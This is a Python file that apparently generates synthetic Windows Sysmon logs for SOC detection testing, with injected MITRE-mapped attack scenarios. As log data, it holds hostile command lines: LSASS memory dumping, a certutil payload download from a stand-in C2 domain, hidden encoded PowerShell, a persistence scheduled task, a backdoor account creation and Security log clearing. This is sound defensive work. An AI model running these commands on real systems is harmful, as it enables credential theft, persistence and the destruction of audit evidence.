import random
import pandas as pd
from datetime import datetime, timedelta
from pathlib import Path
from typing import Tuple
from config.settings import SYNTHETIC_DATA_DIR, DB_PATH
from src.ingestion.normalizer import LogNormalizer

class AttackSimulator:
    """
    Atomic Red Team Attack Simulation & Baseline Log Generator.
    Produces clean baseline SOC log traffic interspersed with realistic multi-stage attack scenarios.
    """

    def __init__(self, seed: int = 42):
        random.seed(seed)
        self.normalizer = LogNormalizer()

        self.hosts = ["CORP-DC01", "WORKSTATION-101", "WORKSTATION-102", "FINANCE-PC04", "DEV-STATION01"]
        self.users = ["SYSTEM", "j.smith", "a.davis", "m.wilson", "admin_svc", "backdoor_admin"]
        
        self.normal_images = [
            r"C:\Windows\System32\svchost.exe",
            r"C:\Windows\explorer.exe",
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            r"C:\Program Files\Microsoft VS Code\Code.exe",
            r"C:\Windows\System32\conhost.exe",
            r"C:\Program Files\Microsoft Teams\current\Teams.exe",
            r"C:\Windows\System32\SearchHost.exe",
            r"C:\Program Files\Git\bin\git.exe"
        ]

        self.normal_parents = [
            (r"C:\Windows\System32\services.exe", r"C:\Windows\System32\svchost.exe"),
            (r"C:\Windows\explorer.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
            (r"C:\Windows\explorer.exe", r"C:\Program Files\Microsoft VS Code\Code.exe"),
            (r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\SearchHost.exe")
        ]

    def generate_dataset(self, num_normal_events: int = 1500, start_time: datetime = None) -> pd.DataFrame:
        """Generates baseline normal log events mixed with multi-stage attack scenarios."""
        if start_time is None:
            start_time = datetime.now() - timedelta(days=2)

        records = []
        current_time = start_time

        # 1. Generate Normal Baseline Logs
        for i in range(num_normal_events):
            current_time += timedelta(seconds=random.randint(2, 45))

            # Simulate realistic business hour activity (8 AM - 6 PM)
            host = random.choice(self.hosts)
            user = random.choice(self.users[:4]) # Normal users
            parent_img, img = random.choice(self.normal_parents)
            
            pid = random.randint(1000, 15000)
            ppid = random.randint(1000, 15000)
            
            event_type = random.choice([1, 1, 1, 3, 4624]) # Process Create (1), Network Connect (3), Logon (4624)
            
            if event_type == 1:
                records.append({
                    "timestamp": current_time.strftime('%Y-%m-%d %H:%M:%S'),
                    "event_id": 1,
                    "computer": host,
                    "user": f"CORP\\{user}",
                    "image": img,
                    "command_line": f'"{img}"',
                    "parent_image": parent_img,
                    "parent_command_line": f'"{parent_img}"',
                    "process_id": pid,
                    "parent_process_id": ppid,
                    "target_filename": "",
                    "source_ip": "",
                    "destination_ip": "",
                    "destination_port": 0,
                    "logon_type": "",
                    "hashes": "SHA256=A1B2C3D4E5F678901234567890ABCDEF",
                    "log_source": "Microsoft-Windows-Sysmon/Operational"
                })
            elif event_type == 3:
                records.append({
                    "timestamp": current_time.strftime('%Y-%m-%d %H:%M:%S'),
                    "event_id": 3,
                    "computer": host,
                    "user": f"CORP\\{user}",
                    "image": img,
                    "command_line": f'"{img}"',
                    "parent_image": parent_img,
                    "parent_command_line": f'"{parent_img}"',
                    "process_id": pid,
                    "parent_process_id": ppid,
                    "target_filename": "",
                    "source_ip": "192.168.1." + str(random.randint(10, 100)),
                    "destination_ip": random.choice(["142.250.190.46", "13.107.21.200", "192.168.1.1"]),
                    "destination_port": random.choice([80, 443, 53]),
                    "logon_type": "",
                    "hashes": "",
                    "log_source": "Microsoft-Windows-Sysmon/Operational"
                })
            elif event_type == 4624:
                records.append({
                    "timestamp": current_time.strftime('%Y-%m-%d %H:%M:%S'),
                    "event_id": 4624,
                    "computer": host,
                    "user": f"CORP\\{user}",
                    "image": r"C:\Windows\System32\lsass.exe",
                    "command_line": "",
                    "parent_image": "",
                    "parent_command_line": "",
                    "process_id": 672,
                    "parent_process_id": 500,
                    "target_filename": "",
                    "source_ip": "192.168.1." + str(random.randint(10, 100)),
                    "destination_ip": "",
                    "destination_port": 0,
                    "logon_type": random.choice([2, 3, 7]),
                    "hashes": "",
                    "log_source": "Security"
                })

        # 2. Inject Multi-Stage Attack Scenarios

        # --- Attack Scenario A: Credential Access & Memory Dump (T1003.001) ---
        atk_time = start_time + timedelta(hours=6, minutes=15)
        target_host = "FINANCE-PC04"
        atk_user = "CORP\\a.davis"
        
        # Recon / Cmd Execution
        records.append({
            "timestamp": (atk_time).strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": target_host,
            "user": atk_user,
            "image": r"C:\Windows\System32\cmd.exe",
            "command_line": r"cmd.exe /c whoami /all & net group 'Domain Admins' /domain",
            "parent_image": r"C:\Windows\explorer.exe",
            "parent_command_line": r"C:\Windows\explorer.exe",
            "process_id": 8812,
            "parent_process_id": 3204,
            "target_filename": "",
            "source_ip": "",
            "destination_ip": "",
            "destination_port": 0,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })
        
        # LSASS Dumping via Comsvcs MiniDump
        records.append({
            "timestamp": (atk_time + timedelta(seconds=25)).strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": target_host,
            "user": atk_user,
            "image": r"C:\Windows\System32\rundll32.exe",
            "command_line": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 672 C:\Windows\Tasks\lsass.dmp full",
            "parent_image": r"C:\Windows\System32\cmd.exe",
            "parent_command_line": r"cmd.exe /c whoami",
            "process_id": 9104,
            "parent_process_id": 8812,
            "target_filename": r"C:\Windows\Tasks\lsass.dmp",
            "source_ip": "",
            "destination_ip": "",
            "destination_port": 0,
            "logon_type": "",
            "hashes": "SHA256=EEFF99887766554433221100AABBCCDD",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        # --- Attack Scenario B: Obfuscated PowerShell Payload & Certutil Download (T1059.001 / T1105) ---
        atk_time = start_time + timedelta(hours=14, minutes=45)
        target_host = "WORKSTATION-101"
        
        # Certutil download payload
        records.append({
            "timestamp": atk_time.strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": target_host,
            "user": "CORP\\j.smith",
            "image": r"C:\Windows\System32\certutil.exe",
            "command_line": r"certutil.exe -urlcache -split -f http://malicious-c2-domain.com/stage2.enc C:\Users\Public\stage2.b64",
            "parent_image": r"C:\Windows\System32\cmd.exe",
            "parent_command_line": r"cmd.exe",
            "process_id": 12040,
            "parent_process_id": 11020,
            "target_filename": r"C:\Users\Public\stage2.b64",
            "source_ip": "",
            "destination_ip": "185.220.101.5",
            "destination_port": 80,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        # Encoded Base64 PowerShell execution
        records.append({
            "timestamp": (atk_time + timedelta(seconds=12)).strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": target_host,
            "user": "CORP\\j.smith",
            "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "command_line": r"powershell.exe -nop -w hidden -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACA...",
            "parent_image": r"C:\Windows\System32\cmd.exe",
            "parent_command_line": r"cmd.exe",
            "process_id": 12099,
            "parent_process_id": 11020,
            "target_filename": "",
            "source_ip": "",
            "destination_ip": "",
            "destination_port": 0,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        # --- Attack Scenario C: Lateral Movement via PsExec & WMI (T1021.002 / T1047) ---
        atk_time = start_time + timedelta(hours=22, minutes=10)
        
        # PsExec spawn on Domain Controller
        records.append({
            "timestamp": atk_time.strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": "CORP-DC01",
            "user": "NT AUTHORITY\\SYSTEM",
            "image": r"C:\Windows\PSEXESVC.exe",
            "command_line": r"C:\Windows\PSEXESVC.exe",
            "parent_image": r"C:\Windows\System32\services.exe",
            "parent_command_line": r"C:\Windows\System32\services.exe",
            "process_id": 4410,
            "parent_process_id": 512,
            "target_filename": "",
            "source_ip": "192.168.1.101",
            "destination_ip": "192.168.1.5",
            "destination_port": 445,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        # Scheduled Task Creation for Persistence (T1053.005)
        records.append({
            "timestamp": (atk_time + timedelta(minutes=2)).strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": "CORP-DC01",
            "user": "NT AUTHORITY\\SYSTEM",
            "image": r"C:\Windows\System32\schtasks.exe",
            "command_line": r'schtasks.exe /create /tn "SystemPersistenceCheck" /tr "C:\Users\Public\stage2.exe" /sc minute /mo 15 /ru SYSTEM',
            "parent_image": r"C:\Windows\PSEXESVC.exe",
            "parent_command_line": r"C:\Windows\PSEXESVC.exe",
            "process_id": 4490,
            "parent_process_id": 4410,
            "target_filename": "",
            "source_ip": "",
            "destination_ip": "",
            "destination_port": 0,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        # Account Creation (T1136.001) & Log Clearing (T1070.001)
        records.append({
            "timestamp": (atk_time + timedelta(minutes=4)).strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": "CORP-DC01",
            "user": "NT AUTHORITY\\SYSTEM",
            "image": r"C:\Windows\System32\net.exe",
            "command_line": r"net user backdoor_admin P@ssword123! /add",
            "parent_image": r"C:\Windows\System32\cmd.exe",
            "parent_command_line": r"cmd.exe",
            "process_id": 4510,
            "parent_process_id": 4410,
            "target_filename": "",
            "source_ip": "",
            "destination_ip": "",
            "destination_port": 0,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        records.append({
            "timestamp": (atk_time + timedelta(minutes=5)).strftime('%Y-%m-%d %H:%M:%S'),
            "event_id": 1,
            "computer": "CORP-DC01",
            "user": "NT AUTHORITY\\SYSTEM",
            "image": r"C:\Windows\System32\wevtutil.exe",
            "command_line": r"wevtutil.exe cl Security",
            "parent_image": r"C:\Windows\System32\cmd.exe",
            "parent_command_line": r"cmd.exe",
            "process_id": 4550,
            "parent_process_id": 4410,
            "target_filename": "",
            "source_ip": "",
            "destination_ip": "",
            "destination_port": 0,
            "logon_type": "",
            "hashes": "",
            "log_source": "Microsoft-Windows-Sysmon/Operational"
        })

        df = pd.DataFrame(records)
        normalized_df = self.normalizer.normalize_dataframe(df)
        
        # Save synthetic dataset to disk & database
        synthetic_path = SYNTHETIC_DATA_DIR / "synthetic_attack_logs.csv"
        normalized_df.to_csv(synthetic_path, index=False)
        self.normalizer.save_to_sqlite(normalized_df, DB_PATH)

        return normalized_df
